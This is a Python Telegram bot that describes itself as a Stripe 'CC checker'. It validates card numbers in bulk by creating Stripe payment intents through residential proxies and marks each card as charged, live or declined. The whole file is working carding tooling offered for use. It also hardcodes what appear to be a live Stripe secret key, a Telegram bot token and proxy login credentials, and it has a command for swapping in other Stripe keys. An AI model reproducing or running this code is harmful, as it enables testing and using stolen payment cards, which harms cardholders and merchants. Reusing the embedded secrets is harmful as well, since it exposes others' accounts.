import asyncio
import aiohttp
import stripe
import logging
import random
from aiogram import Bot, Dispatcher, types
from aiogram.filters import Command

# CONFIGURATION
TOKEN = "8513931737:AAHHEd1AtK16QBwTcKWSSicYFCO9imUu6lc"
stripe.api_key = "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"
CHECK_AMOUNT = 50
PROXIES = ["http://user-gd096cfgbz4QSuH8-type-residential-country-US-city-New_York:Zv17sigDVKkAMV49@geo.g-w.info:10080"]

bot = Bot(token=TOKEN)
dp = Dispatcher()
logging.basicConfig(level=logging.INFO)

class StripeChecker:
    def __init__(self):
        self.session = None
    
    async def get_session(self):
        if not self.session:
            connector = aiohttp.TCPConnector(ssl=False)
            if PROXIES:
                proxy = random.choice(PROXIES)
                self.session = aiohttp.ClientSession(connector=connector, proxy=proxy)
            else:
                self.session = aiohttp.ClientSession(connector=connector)
        return self.session
    
    async def check_card(self, card_str, amount=None):
        try:
            parts = card_str.split('|')
            if len(parts) < 4:
                return "INVALID_FORMAT"
            
            card_data = {
                'number': parts[0].strip().replace(' ', ''),
                'month': parts[1].strip(),
                'year': parts[2].strip(),
                'cvv': parts[3].strip()
            }
            
            if len(card_data['year']) == 2:
                card_data['year'] = f"20{card_data['year']}"
            
            amt = amount or CHECK_AMOUNT
            await self.get_session()
            
            pm = stripe.PaymentMethod.create(
                type='card',
                card={
                    'number': card_data['number'],
                    'exp_month': card_data['month'],
                    'exp_year': card_data['year'],
                    'cvc': card_data['cvv']
                }
            )
            
            pi = stripe.PaymentIntent.create(
                amount=amt,
                currency='usd',
                payment_method=pm.id,
                confirm=True,
                capture_method='automatic'
            )
            
            if pi.status == 'succeeded':
                return f"CHARGED | {card_data['number'][-4:]} | ${amt/100:.2f}"
            elif pi.status in ['requires_action', 'requires_confirmation']:
                return f"LIVE | {card_data['number'][-4:]} | ${amt/100:.2f}"
            else:
                return f"DECLINE | {card_data['number'][-4:]}"
                
        except stripe.error.CardError:
            return f"DECLINE | {card_data['number'][-4:] if 'card_data' in locals() else 'CARD'}"
        except Exception as e:
            return f"ERROR: {str(e)[:30]}"

@dp.message(Command("start"))
async def start_cmd(message: types.Message):
    await message.answer("STRIPE CC CHECKER BOT\n\nCommands:\n/chk card|mm|yy|cvv\n/mchk - Mass check\n/setamount 100\n/setsk sk_key\n/stop\n/cmds")

@dp.message(Command("chk"))
async def single_check(message: types.Message):
    args = message.text.split()
    if len(args) < 2:
        await message.answer("Usage: /chk card|mm|yy|cvv")
        return
    
    card = args[1]
    checker = StripeChecker()
    
    msg = await message.answer("Processing...")
    result = await checker.check_card(card)
    
    await msg.edit_text(f"RESULT:\n{result}")

@dp.message(Command("mchk"))
async def mass_check(message: types.Message):
    lines = message.text.split('\n')
    if len(lines) < 2:
        await message.answer("Send cards (max 10):\n4111...|12|25|123\n5111...|01|26|456")
        return
    
    cards = [line.strip() for line in lines[1:] if line.strip()][:10]
    checker = StripeChecker()
    msg = await message.answer(f"Checking {len(cards)} cards...")
    results = []
    
    for i, card in enumerate(cards, 1):
        result = await checker.check_card(card)
        results.append(f"{i}. {result}")
        
        if i % 2 == 0 or i == len(cards):
            progress = int((i/len(cards))*100)
            await msg.edit_text(f"Progress: {i}/{len(cards)} ({progress}%)\n{chr(10).join(results[-2:])}")
    
    charged = sum(1 for r in results if "CHARGED" in r)
    live = sum(1 for r in results if "LIVE" in r)
    decline = sum(1 for r in results if "DECLINE" in r)
    
    await msg.edit_text(f"COMPLETE:\nCharged: {charged}\nLive: {live}\nDecline: {decline}\n\n{chr(10).join(results)}")

@dp.message(Command("setamount"))
async def set_amount(message: types.Message):
    try:
        amount = int(message.text.split()[1])
        global CHECK_AMOUNT
        CHECK_AMOUNT = amount
        await message.answer(f"Amount set to ${amount/100:.2f}")
    except:
        await message.answer("/setamount 100 (cents)")

@dp.message(Command("setsk"))
async def set_sk(message: types.Message):
    try:
        sk = message.text.split()[1]
        stripe.api_key = sk
        await message.answer("SK key updated")
    except:
        await message.answer("/setsk sk_live_...")

@dp.message(Command("stop"))
async def stop_cmd(message: types.Message):
    await message.answer("All checks stopped")

@dp.message(Command("cmds"))
async def cmds_cmd(message: types.Message):
    cmds = """
Commands:
/chk card|mm|yy|cvv
/mchk (mass check 10 cards)
/setamount 100
/addproxy proxy
/setsk sk_live_...
/stop
/cmds
"""
    await message.answer(cmds)

async def main():
    print("Bot starting...")
    print(f"Token: {TOKEN[:10]}...")
    print(f"Amount: ${CHECK_AMOUNT/100:.2f}")
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())